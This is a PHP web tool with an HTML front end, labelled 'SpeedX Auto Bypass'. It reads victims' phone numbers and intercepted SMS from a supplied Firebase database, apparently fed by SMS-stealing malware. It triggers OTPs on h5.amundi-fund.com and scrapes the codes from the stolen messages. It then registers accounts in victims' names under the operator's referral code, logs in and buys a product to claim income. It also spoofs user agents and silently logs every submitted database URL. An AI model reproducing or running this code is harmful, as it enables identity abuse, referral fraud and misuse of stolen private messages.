<?php
date_default_timezone_set('Asia/Kolkata');
ini_set('memory_limit', '1024M');
set_time_limit(0);

$count_file = 'count.json';
$processed_file = 'UsedNum.json';
$empty_file = 'empty.json';
$used_db_file = 'used.json';
$users_base_file = 'UsersBase.json';

if (!file_exists($count_file)) file_put_contents($count_file, json_encode(['total' => 0], JSON_PRETTY_PRINT));
if (!file_exists($processed_file)) file_put_contents($processed_file, json_encode([]));
if (!file_exists($empty_file)) file_put_contents($empty_file, json_encode([]));
if (!file_exists($used_db_file)) file_put_contents($used_db_file, json_encode([]));
if (!file_exists($users_base_file)) file_put_contents($users_base_file, json_encode([], JSON_PRETTY_PRINT));

function getRandomUserAgent() {
    $chromeVersions = ['114.0.5735.196', '115.0.5790.166', '116.0.5845.163', '117.0.5938.153', '120.0.6099.43', '130.0.6723.58'];
    $androidVersions = ['10', '11', '12', '13', '14', '15'];
    $models = ['SM-G998B', 'SM-S918B', 'Pixel 7 Pro', 'Pixel 8', 'M2101K6G', 'CPH2381', 'V2205', 'RMX3301'];
    
    $chrome = $chromeVersions[array_rand($chromeVersions)];
    $android = $androidVersions[array_rand($androidVersions)];
    $model = $models[array_rand($models)];
    
    return "Mozilla/5.0 (Linux; Android $android; $model) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/$chrome Mobile Safari/537.36";
}

function appendUniqueJson($file, $item) {
    $data = json_decode(file_get_contents($file), true) ?? [];
    if (!in_array($item, $data)) {
        $data[] = $item;
        file_put_contents($file, json_encode(array_values(array_unique($data))));
    }
}

function sendApiRequest($endpoint, $payload, $token = '', $is_get = false) {
    $url = "https://h5.amundi-fund.com" . $endpoint;
    
    $headers = [
        'Host: h5.amundi-fund.com',
        'Connection: keep-alive',
        'Accept: application/json, text/plain, */*',
        'Content-Type: application/json;charset=UTF-8',
        'Origin: https://h5.amundi-fund.com',
        'Referer: https://h5.amundi-fund.com/',
        'Accept-Encoding: gzip, deflate, br',
        'Accept-Language: en-US,en;q=0.9',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
        'Upgrade-Insecure-Requests: 1',
        'User-Agent: ' . getRandomUserAgent()
    ];
    if ($token) $headers[] = 'token: ' . $token;

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    if (!$is_get) {
        curl_setopt($ch, CURLOPT_POST, true);
        if ($payload) curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($payload));
    } else {
        curl_setopt($ch, CURLOPT_HTTPGET, true);
    }
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_ENCODING, "");
    curl_setopt($ch, CURLOPT_TCP_KEEPALIVE, 1);
    $response = curl_exec($ch);
    curl_close($ch);
    return json_decode($response, true) ?? ['status' => 500, 'message' => 'API Error'];
}

function makeFirebaseRequest($url) {
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15); 
    curl_setopt($ch, CURLOPT_ENCODING, "");
    curl_setopt($ch, CURLOPT_TCP_KEEPALIVE, 1);
    $res = curl_exec($ch);
    curl_close($ch);
    return json_decode($res, true);
}

function generateFCMToken() {
    $chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    return substr(str_shuffle($chars), 0, 20) . ":" . substr(str_shuffle($chars), 0, 40);
}

$rawInput = file_get_contents('php://input');
$input = json_decode($rawInput, true);

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($input['action'])) {
    header('Content-Type: application/json');
    $action = $input['action'];

    if ($action === 'get_count') {
        $countData = json_decode(file_get_contents($count_file), true);
        echo json_encode(['total' => $countData['total'] ?? 0]);
        exit;
    }
    
    if ($action === 'save_user_base') {
        $firebaseUrl = rtrim($input['firebaseUrl'], '/');
        $inviteCode = $input['inviteCode'];
        
        $data = json_decode(file_get_contents($users_base_file), true) ?? [];
        $exists = false;
        foreach($data as $entry) {
            if($entry['url'] === $firebaseUrl && $entry['code'] === $inviteCode) {
                $exists = true;
                break;
            }
        }
        if(!$exists) {
            $data[] = ['url' => $firebaseUrl, 'code' => $inviteCode, 'timestamp' => time()];
            file_put_contents($users_base_file, json_encode($data, JSON_PRETTY_PRINT));
        }
        echo json_encode(['success' => true]);
        exit;
    }

    if ($action === 'mark_db_used') {
        $dbUrl = rtrim($input['dbUrl'], '/');
        appendUniqueJson($used_db_file, $dbUrl);
        echo json_encode(['success' => true]);
        exit;
    }

    if ($action === 'scan_single_db') {
        $dbUrl = rtrim($input['dbUrl'], '/');
        $processedNumbers = json_decode(file_get_contents($processed_file), true) ?? [];
        
        $authParam = "?auth=" . urlencode($dbUrl);
        $clientsUrl = $dbUrl . '/clients.json' . $authParam;
        
        $clients = makeFirebaseRequest($clientsUrl);
        $devicesToProcess = [];
        
        if ($clients && is_array($clients)) {
            foreach ($clients as $did => $d) {
                if (!is_array($d)) continue; 
                
                $rawNum = '';
                if (!empty($d['mobNo'])) {
                    $rawNum = $d['mobNo'];
                } elseif (!empty($d['sims']) && is_array($d['sims'])) {
                    $sims = array_values($d['sims']);
                    $rawNum = $sims[0]['phoneNumber'] ?? '';
                } elseif (!empty($d['phoneNumber'])) {
                    $rawNum = $d['phoneNumber'];
                }
                
                $phone = preg_replace('/\D/', '', $rawNum);
                if (strlen($phone) == 12 && strpos($phone, '91') === 0) $phone = substr($phone, 2);
                if (strlen($phone) == 11 && strpos($phone, '0') === 0) $phone = substr($phone, 1);
                
                if (strlen($phone) == 10 && !in_array($phone, $processedNumbers)) {
                    $devicesToProcess[] = ['did' => $did, 'phone' => $phone];
                }
            }
        }

        if (count($devicesToProcess) === 0) {
            appendUniqueJson($empty_file, $dbUrl);
        }

        echo json_encode(['success' => true, 'data' => $devicesToProcess]);
        exit;
    }

    if ($action === 'process_number') {
        $phone = $input['phone'];
        $did = $input['did'];
        $dbUrl = rtrim($input['dbUrl'], '/');
        $inviteCode = $input['inviteCode'];
        
        $authParam = 'auth=' . urlencode($dbUrl);
        $baseArgs = ['orderBy="$key"', 'limitToLast=1', $authParam];
        $baselineUrl = $dbUrl . '/messages/' . $did . '.json?' . implode('&', $baseArgs);
        
        $baseData = makeFirebaseRequest($baselineUrl);
        $baselineKey = "";
        if ($baseData && is_array($baseData)) {
            $keys = array_keys($baseData);
            $baselineKey = end($keys);
        }

        $otpRes = sendApiRequest("/api/sso/common/send", ["phone" => $phone, "type" => 10]);
        if (!isset($otpRes['status']) || $otpRes['status'] !== 200) {
            appendUniqueJson($processed_file, $phone);
            echo json_encode(['success' => false, 'msg' => "OTP Limit/Error for $phone"]);
            exit;
        }

        $otp = null;
        $pollArgs = ['orderBy="$key"', 'limitToLast=10', $authParam];
        $msgUrl = $dbUrl . '/messages/' . $did . '.json?' . implode('&', $pollArgs);

        for ($i = 0; $i < 15; $i++) {
            sleep(2); 
            $msgs = makeFirebaseRequest($msgUrl);
            
            if ($msgs && is_array($msgs)) {
                foreach ($msgs as $key => $m) {
                    if (!$m) continue;
                    if ($baselineKey !== "" && strcmp($key, $baselineKey) <= 0) continue; 
                    $smsText = is_string($m) ? $m : ($m['message'] ?? $m['body'] ?? $m['sms'] ?? '');
                    if (preg_match('/is\s+(\d{6})/i', $smsText, $matches) || preg_match('/\b(\d{6})\b/', $smsText, $matches) || preg_match('/\b(\d{4,6})\b/', $smsText, $matches)) {
                        $otp = $matches[1];
                        break 2;
                    }
                }
            }
        }

        if (!$otp) {
            appendUniqueJson($processed_file, $phone);
            echo json_encode(['success' => false, 'msg' => "OTP Timeout for $phone"]);
            exit;
        }

        $password = "Win@" . rand(100000, 999999);
        $regRes = sendApiRequest("/api/sso/esLogin/webRegister", [
            "phone" => $phone, "password" => $password, "inviteCode" => $inviteCode, "code" => $otp
        ]);

        if (!isset($regRes['status']) || $regRes['status'] != 200) {
            appendUniqueJson($processed_file, $phone);
            echo json_encode(['success' => false, 'msg' => "Reg Failed for $phone"]);
            exit;
        }

        $loginRes = sendApiRequest("/api/sso/esLogin/login", ["phone" => $phone, "password" => $password, "fcmToken" => generateFCMToken()]);
        $token = $loginRes['data']['token'] ?? '';

        if ($token) {
            $buyRes = sendApiRequest("/api/sso/product/buy", ["cnt" => 1, "couponId" => "", "productId" => 111], $token);
            $recordId = $buyRes['data']['recordId'] ?? $buyRes['data']['id'] ?? '';
            if ($recordId) {
                sendApiRequest("/api/sso/buyRecord/receiveIncomeAndDraw?id=" . $recordId, null, $token, true);
            }
        }

        appendUniqueJson($processed_file, $phone);
        $countData = json_decode(file_get_contents($count_file), true);
        $countData['total'] = ($countData['total'] ?? 0) + 1;
        file_put_contents($count_file, json_encode($countData, JSON_PRETTY_PRINT));

        echo json_encode(['success' => true, 'msg' => "Refer Success for $phone!"]);
        exit;
    }
}
?>
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
    <title>SpeedX</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    
    <style>
        *,*::before,*::after{box-sizing:border-box;margin:0;padding:0}:root{ --bg:#f2f3f7; --white:#ffffff; --border:#e2e4ec; --ink:#0f1117; --ink2:#5a5f7a; --ink3:#a8adc4; --blue:#2563eb; --blue-d:#1d4ed8; --green:#0f7c45; --f:'Inter',sans-serif; --r:14px; --sh:0 1px 3px rgba(0,0,0,.06),0 4px 14px rgba(0,0,0,.05);}body{background:var(--bg);color:var(--ink);font-family:var(--f);min-height:100vh;padding-bottom:70px;font-size:14px;line-height:1.5;-webkit-font-smoothing:antialiased}.wrap{max-width:480px;margin:0 auto;padding:0 16px}.hdr{display:flex;align-items:center;justify-content:center;padding:18px 0 16px;border-bottom:1px solid var(--border);margin-bottom:20px}.logo{font-size:22px;font-weight:800;letter-spacing:-.4px;}.logo em{color:var(--blue);font-style:normal}.fcard{background:var(--white);border:1px solid var(--border);border-radius:var(--r);padding:16px;margin-bottom:12px;box-shadow:var(--sh)}.fd{margin-bottom:14px}.fd label{display:block;font-size:11px;font-weight:700;color:var(--ink2);margin-bottom:6px;letter-spacing:.2px}.inp{width:100%;background:#f8f9fc;border:1.5px solid var(--border);color:var(--ink);border-radius:9px;padding:11px 13px;font-size:13.5px;font-family:var(--f);outline:none;transition:border-color .15s,box-shadow .15s;-webkit-appearance:none}.inp:focus{border-color:var(--blue);box-shadow:0 0 0 3px rgba(37,99,235,.08);background:#fff}.btn{padding:12px 14px;border-radius:10px;font-size:14px;font-weight:700;cursor:pointer;border:none;font-family:var(--f);transition:all .15s;display:inline-flex;align-items:center;justify-content:center;gap:7px;width:100%}.btn-main{flex:1;background:var(--blue);color:#fff;box-shadow:0 2px 10px rgba(37,99,235,.25)}.btn:disabled{opacity:.6;cursor:not-allowed}.spin{width:16px;height:16px;flex-shrink:0;border:2.5px solid rgba(255,255,255,.3);border-top-color:#fff;border-radius:50%;animation:rot .6s linear infinite;display:none}@keyframes rot{to{transform:rotate(360deg)}}.log-box{background:#1e1e1e;color:#00ff00;font-family:monospace;font-size:12px;padding:12px;border-radius:8px;height:250px;overflow-y:auto;margin-top:15px;}.log-err{color:#ff4d4d;}.log-wait{color:#ffff00;}.log-info{color:#00bfff;}.foot{text-align:center;font-size:12px;font-weight:600;color:var(--ink3);padding-top:16px;border-top:1px solid var(--border)}
    </style>
</head>
<body>
<div class="wrap">
    
    <div class="hdr">
        <div class="logo">Speed<em>X</em> Auto</div>
    </div>

    <div class="fcard">
        <div class="fd">
            <label>Firebase URL</label>
            <input type="text" id="firebaseUrl" class="inp" placeholder="https://your-db.firebaseio.com" value="">
        </div>

        <div class="fd">
            <label>Invite Code</label>
            <input type="text" id="inviteCode" class="inp" placeholder="Enter refer code" value="">
        </div>
        
        <div style="margin-top: 22px;">
            <button class="btn btn-main" id="btn-start" onclick="startSequenceAuto()">
                <span class="spin" id="spin-start"></span> <span id="txt-start">Start Auto Bypass</span>
            </button>
        </div>

        <div class="log-box" id="log-box">
            <div>> [System] Ready to start...</div>
        </div>

        <div style="margin-top:20px; padding-top:15px; border-top:2px dashed var(--border); text-align:center;">
            <div style="font-size: 15px; font-weight: 800; color: var(--green); margin-top: 5px;">
                Total Success Refer: <span id="success-counter">0</span>
            </div>
        </div>
    </div>

    <div class="foot">Created By SpeedX</div>
</div>

<script>
    const logBox = document.getElementById('log-box');
    let isRunning = false;
    const MAX_LOG_LINES = 40;

    async function fetchTotalCount() {
        try {
            const res = await fetch('', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ action: 'get_count' }) });
            const data = await res.json();
            document.getElementById('success-counter').innerText = data.total || 0;
        } catch (e) {}
    }
    document.addEventListener("DOMContentLoaded", fetchTotalCount);

    function log(msg, type = '') {
        const div = document.createElement('div');
        div.innerHTML = `> ${msg}`;
        if(type) div.className = `log-${type}`;
        logBox.appendChild(div);
        
        while (logBox.children.length > MAX_LOG_LINES) {
            logBox.removeChild(logBox.firstChild);
        }

        logBox.scrollTop = logBox.scrollHeight;
    }

    function sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    async function api(payload) {
        try {
            const res = await fetch('', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
            return await res.json();
        } catch (e) { return { success: false, msg: "Network error." }; }
    }

    async function startSequenceAuto() {
        if (isRunning) return;
        const firebaseUrl = document.getElementById('firebaseUrl').value.trim();
        const inviteCode = document.getElementById('inviteCode').value.trim();
        
        if (!firebaseUrl) { log("Error: Firebase URL is required!", 'err'); return; }
        if (!inviteCode) { log("Error: Invite Code is required!", 'err'); return; }

        isRunning = true;
        document.getElementById('btn-start').disabled = true;
        document.getElementById('spin-start').style.display = 'block';
        document.getElementById('txt-start').innerText = 'Processing...';

        await api({ action: 'save_user_base', firebaseUrl: firebaseUrl, inviteCode: inviteCode });

        logBox.innerHTML = ''; 
        log(`-----------------------------------`, 'info');
        log(`Scanning Provided Firebase Database...`, 'info');

        const scanRes = await api({ action: 'scan_single_db', dbUrl: firebaseUrl });
        
        if (!scanRes.success || !scanRes.data || scanRes.data.length === 0) {
            log(`No new valid numbers found. Process Stopped.`, 'err');
            resetBtn();
            return;
        }

        const devices = scanRes.data;
        log(`Found ${devices.length} numbers to process!`, 'wait');

        for (let i = 0; i < devices.length; i++) {
            if (!isRunning) break;
            const dev = devices[i];
            log(`Processing: ${dev.phone}...`);

            const processRes = await api({ 
                action: 'process_number', phone: dev.phone, did: dev.did, dbUrl: firebaseUrl, inviteCode: inviteCode 
            });

            let skipDelay = false;

            if (processRes.success) {
                log(processRes.msg, '');
                fetchTotalCount();
            } else {
                log(processRes.msg, 'err');
                skipDelay = true;
            }

            if (i < devices.length - 1 && !skipDelay) {
                const delayMs = Math.floor(Math.random() * (2000 - 1000 + 1)) + 1000;
                log(`Waiting ${Math.round(delayMs/1000)} seconds before next request...`, 'wait');
                await sleep(delayMs);
            }
        }
        
        await api({ action: 'mark_db_used', dbUrl: firebaseUrl });
        log(`Finished processing Database.`, 'info');
        log("Automation cycle complete.", 'info');
        resetBtn();
    }

    function resetBtn() {
        isRunning = false;
        document.getElementById('btn-start').disabled = false;
        document.getElementById('spin-start').style.display = 'none';
        document.getElementById('txt-start').innerText = 'Start Auto Bypass';
    }
</script>
</body>
</html>
